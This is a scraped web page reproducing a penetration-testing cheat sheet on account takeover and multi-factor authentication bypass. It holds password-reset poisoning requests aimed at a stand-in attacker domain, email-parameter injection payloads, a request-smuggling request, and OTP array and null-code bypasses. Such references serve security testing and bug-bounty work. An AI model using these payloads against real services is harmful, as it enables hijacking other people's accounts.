# Account Takeover

Source page: https://hexbrainai.com/payloads/Account%20Takeover

## Overview

> Account Takeover (ATO) is a significant threat in the cybersecurity landscape, involving unauthorized access to users' accounts through various attack vectors.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover

## Password Reset Feature > Password Reset Token Leak via Referrer

1. Request password reset to your email address
2. Click on the password reset link
3. Don't change password
4. Click any 3rd party websites(e.g., Facebook, twitter)
5. Intercept the request in Burp Suite proxy
6. Check if the referer header is leaking password reset token.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#password-reset-token-leak-via-referrer

## Password Reset Feature > Account Takeover Through Password Reset Poisoning

1. Intercept the password reset request in Burp Suite
2. Add or edit the following headers in Burp Suite : Host: [ATTACKER.DOMAIN.TLD] , X-Forwarded-Host: [ATTACKER.DOMAIN.TLD]
3. Forward the request with the modified header http 4 lines Copy 1 2 3 4 POST https://example.com/reset.php HTTP/1.1 Accept : */* Content-Type : application/json Host : [ATTACKER.DOMAIN.TLD]
4. Look for a password reset URL based on the host header like : https://[ATTACKER.DOMAIN.TLD]/reset-password.php?token=TOKEN

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-through-password-reset-poisoning

## Password Reset Feature > Password Reset via Email Parameter

powershell
14 lines
Copy

```
# parameter pollution
[email protected]&[email protected]

# array of emails
{"email":["[email protected]","[email protected]"]}

# carbon copy
[email protected]%0A%0Dcc:[email protected]
[email protected]%0A%0Dbcc:[email protected]

# separator
[email protected],[email protected]
[email protected]%[email protected]
[email protected]|[email protected]
```

Sources:
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#password-reset-via-email-parameter

## Password Reset Feature > IDOR on API Parameters

1. Attacker have to login with their account and go to the Change password feature.
2. Start the Burp Suite and Intercept the request
3. Send it to the repeater tab and edit the parameters : User ID/email powershell 3 lines Copy 1 2 3 POST /api/changepass [...] ("form": {"email":" [email protected] ","password":"securepwd"})

Sources:
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#idor-on-api-parameters

## Password Reset Feature > Weak Password Reset Token

The password reset token should be randomly generated and unique every time.
Try to determine if the token expire or if it's always the same, in some cases the generation algorithm is weak and can be guessed. The following variables might be used by the algorithm.

- Timestamp
- UserID
- Email of User
- Firstname and Lastname
- Date of Birth
- Cryptography
- Number only
- Small token sequence (<6 characters between [A-Z,a-z,0-9])
- Token reuse
- Token expiration date

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#weak-password-reset-token

## Password Reset Feature > Leaking Password Reset Token

1. Trigger a password reset request using the API/UI for a specific email e.g: [email protected]
2. Inspect the server response and check for resetToken
3. Then use the token in an URL like https://example.com/v3/user/password/reset?resetToken=[THE_RESET_TOKEN]&email=[THE_MAIL]

Sources:
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#leaking-password-reset-token

## Password Reset Feature > Password Reset via Username Collision

1. Register on the system with a username identical to the victim's username, but with white spaces inserted before and/or after the username. e.g: "admin "
2. Request a password reset with your malicious username.
3. Use the token sent to your email and reset the victim password.
4. Connect to the victim account with the new password.

The platform CTFd was vulnerable to this attack.
See:
CVE-2020-7245

Sources:
- https://nvd.nist.gov/vuln/detail/CVE-2020-7245
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#password-reset-via-username-collision

## Password Reset Feature > Account Takeover Due To Unicode Normalization Issue

When processing user input involving unicode for case mapping or normalisation, unexpected behavior can occur.

- Victim account: [email protected]
- Attacker account: demⓞ@gmail.com

Unisub - is a tool that can suggest potential unicode characters that may be converted to a given character
.

Unicode pentester cheatsheet
can be used to find list of suitable unicode characters based on platform.

Sources:
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/tomnomnom/hacks/tree/master/unisub
- https://gosecure.github.io/unicode-pentester-cheatsheet/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-due-to-unicode-normalization-issue

## Account Takeover via Web Vulnerabilities > Account Takeover via Cross Site Scripting

1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : *.domain.com
2. Leak the current sessions cookie
3. Authenticate as the user using the cookie

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-via-cross-site-scripting

## Account Takeover via Web Vulnerabilities > Account Takeover via HTTP Request Smuggling

Refer to
HTTP Request Smuggling
vulnerability page.

1. Use smuggler to detect the type of HTTP Request Smuggling (CL, TE, CL.TE) powershell 3 lines Copy 1 2 3 git clone https://github.com/defparam/smuggler.git cd smuggler python3 smuggler.py -h
2. Craft a request which will overwrite the POST / HTTP/1.1 with the following data: powershell 2 lines Copy 1 2 GET http://[ATTACKER.DOMAIN.TLD] HTTP/1.1 X:
3. Final request could look like the following powershell 10 lines Copy 1 2 3 4 5 6 7 8 9 10 GET / HTTP/1.1 Transfer-Encoding: chunked Host: something.com User-Agent: Smuggler/v1.0 Content-Length: 83 0 GET http://[ATTACKER.DOMAIN.TLD] HTTP/1.1 X: X

Hackerone reports exploiting this bug

- https://hackerone.com/reports/737140
- https://hackerone.com/reports/771666

Sources:
- https://hackerone.com/reports/737140
- https://hackerone.com/reports/771666
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-via-http-request-smuggling

## Account Takeover via Web Vulnerabilities > Account Takeover via CSRF

1. Create a payload for the CSRF, e.g: "HTML form with auto submit for a password change"
2. Send the payload

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-via-csrf

## Account Takeover via Web Vulnerabilities > Account Takeover via JWT

JSON Web Token might be used to authenticate a user.

- Edit the JWT with another User ID / Email
- Check for weak JWT signature

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/README.md#account-takeover-via-jwt

## mfa-bypass

> Multi-Factor Authentication (MFA) is a security measure that requires users to provide two or more verification factors to gain access to a system, application, or network. It combines something the user knows (like a password), something they have (like a phone or security token), and/or something they are (biometric verification). This layered approach enhances security by making unauthorized access more difficult, even if a password is compromised.
> MFA Bypasses are techniques attackers use to circumvent MFA protections. These methods can include exploiting weaknesses in MFA implementations, intercepting authentication tokens, leveraging social engineering to manipulate users or support staff, or exploiting session-based vulnerabilities.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#mfa-bypasses

## 2FA Bypasses > Response Manipulation

If response is
"success":false
Change it to
"success":true

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#response-manipulation

## 2FA Bypasses > Status Code Manipulation

If Status Code is
4xx
Try changing it to
200 OK
and see if it bypass restrictions

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#status-code-manipulation

## 2FA Bypasses > 2FA Code Leakage in Response

Check the response of the 2FA Code Triggering Request for leaked code.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#2fa-code-leakage-in-response

## 2FA Bypasses > JS File Analysis

Rare but some JS Files may contain info about the 2FA Code, worth giving a shot

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#js-file-analysis

## 2FA Bypasses > Lack of Brute-Force Protection

Possible to brute-force any length 2FA Code

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#lack-of-brute-force-protection

## 2FA Bypasses > Missing 2FA Code Integrity Validation

Code for any user account can be used to bypass the 2FA

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#missing-2fa-code-integrity-validation

## 2FA Bypasses > CSRF on 2FA Disabling

No CSRF Protection on disabling 2FA, also there is no auth confirmation

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#csrf-on-2fa-disabling

## 2FA Bypasses > Password Reset Disable 2FA

2FA gets disabled on password change/email change

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#password-reset-disable-2fa

## 2FA Bypasses > Backup Code Abuse

Bypassing 2FA by abusing the Backup code feature
Use the above-mentioned techniques to bypass the Backup Code to remove/reset 2FA restrictions

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#backup-code-abuse

## 2FA Bypasses > Clickjacking on 2FA Disabling Page

Iframing the 2FA Disabling page and social engineering victim to disable the 2FA

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#clickjacking-on-2fa-disabling-page

## 2FA Bypasses > Enabling 2FA doesn't expire Previously active Sessions

If the session is already hijacked and there is a session timeout vulnerability

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#enabling-2fa-doesnt-expire-previously-active-sessions

## 2FA Bypasses > Bypass 2FA by Force Browsing

If the application redirects to
/my-account
url upon login while 2FA is disabled, try replacing
/2fa/verify
with
/my-account
while 2FA is enabled to bypass verification.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#bypass-2fa-by-force-browsing

## 2FA Bypasses > Bypass 2FA with null or 000000

Enter the code
000000
or
null
to bypass 2FA protection.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#bypass-2fa-with-null-or-000000

## 2FA Bypasses > Bypass 2FA with array

json
11 lines
Copy

```
{
    "otp":[
        "1234",
        "1111",
        "1337", // GOOD OTP
        "2222",
        "3333",
        "4444",
        "5555"
    ]
}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Account%20Takeover/mfa-bypass.md#bypass-2fa-with-array
